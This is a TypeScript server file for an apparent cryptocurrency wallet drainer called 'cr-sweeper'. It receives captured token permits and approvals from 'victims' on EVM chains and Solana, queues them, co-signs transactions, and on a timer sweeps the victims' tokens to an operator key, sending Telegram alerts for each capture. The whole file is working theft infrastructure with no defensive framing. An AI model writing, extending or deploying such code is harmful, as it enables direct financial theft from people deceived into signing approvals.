import { createServer } from "node:http";
import { NETS, PORT, POLL_MS, AUTO_SWEEP, OPERATOR_EVM_PK, OPERATOR_SOL_PK } from "./config.js";
import { addJob, addSolJob, event, stats } from "./db.js";
import { runChain, watch, operator, detect } from "./evm.js";
import { cosign, runSol, operator as solOperator } from "./sol.js";
import { alert } from "./tg.js";

const json = (res: any, code: number, body: unknown) => {
  res.writeHead(code, {
    "content-type": "application/json",
    "access-control-allow-origin": "*",
    "access-control-allow-headers": "content-type",
    "access-control-allow-methods": "GET,POST,OPTIONS",
  });
  res.end(JSON.stringify(body));
};

const read = (req: any) =>
  new Promise<any>((resolve) => {
    let b = "";
    req.on("data", (c: Buffer) => {
      b += c;
      if (b.length > 1e6) req.destroy();
    });
    req.on("end", () => {
      try {
        resolve(JSON.parse(b || "{}"));
      } catch {
        resolve({});
      }
    });
  });

const ips = new Map<string, { n: number; t: number }>();
function rate(ip: string) {
  const now = Date.now();
  const e = ips.get(ip);
  if (!e || now - e.t > 60_000) {
    ips.set(ip, { n: 1, t: now });
    return true;
  }
  e.n++;
  return e.n < 120;
}

const server = createServer(async (req, res) => {
  const url = new URL(req.url || "/", "http://x");
  if (req.method === "OPTIONS") return json(res, 204, {});

  if (url.pathname === "/health") {
    return json(res, 200, { ok: true, up: process.uptime(), operator, sol: solOperator.publicKey.toBase58() });
  }
  if (url.pathname === "/stats") return json(res, 200, stats());

  if (req.method === "POST" && url.pathname === "/watch") {
    const b = await read(req);
    const found = await watch(Number(b.chainId), Array.isArray(b.victims) ? b.victims : []);
    return json(res, 200, { found });
  }

  if (req.method === "POST" && url.pathname === "/capture") {
    const ip = (req.headers["x-forwarded-for"] as string)?.split(",")[0]?.trim() || req.socket.remoteAddress || "?";
    if (!rate(ip)) return json(res, 429, { ok: false });

    const b = await read(req);
    try {
      if (b.kind === "permit") {
        addJob({ chainId: b.chainId, victim: b.victim, token: b.token, kind: "permit", permit: b });
        event("capture", b);
        await alert("🪝 Permit captured", [
          `${NETS.find((n) => n.id === b.chainId)?.name ?? b.chainId}`,
          `victim ${b.victim}`,
          `token ${b.token}`,
        ]);
      } else if (b.kind === "approve") {
        addJob({ chainId: b.chainId, victim: b.victim, token: b.token, kind: "approve" });
        event("capture", b);
        await alert("🪝 Approval", [`chain ${b.chainId}`, `victim ${b.victim}`, `tx ${b.txHash}`]);
      } else if (b.kind === "sol-approve") {
        const sig = await cosign(b.signed);
        addSolJob(b.victim, b.mint);
        event("capture", { ...b, sig, signed: undefined });
      } else {
        event("manual", b);
      }
      return json(res, 200, { ok: true });
    } catch (e: any) {
      event("error", { err: e.message, body: b });
      return json(res, 400, { ok: false, err: e.message });
    }
  }

  json(res, 200, {
    name: "cr-sweeper",
    chains: NETS.map((n) => n.name),
    endpoints: ["POST /capture", "POST /watch", "GET /health", "GET /stats"],
  });
});

server.listen(PORT, () => console.log(`sweeper :${PORT} operator ${operator}`));

if (!OPERATOR_EVM_PK || !OPERATOR_SOL_PK) {
  console.warn("missing OPERATOR_*_PK — captures will land but sweeps will fail");
}

async function tick() {
  for (const net of NETS) {
    if (!AUTO_SWEEP) break;
    await detect(net).catch((e) => event("detect", { net: net.name, err: e.message }));
    await runChain(net).catch((e) => event("loop", { net: net.name, err: e.message }));
  }
  if (AUTO_SWEEP && OPERATOR_SOL_PK) await runSol().catch((e) => event("loop", { err: e.message }));
}

setInterval(() => void tick(), POLL_MS);
setTimeout(() => void tick(), 2500);
void alert("🟢 Sweeper online", [`operator ${operator}`, `${NETS.length} chains`]);
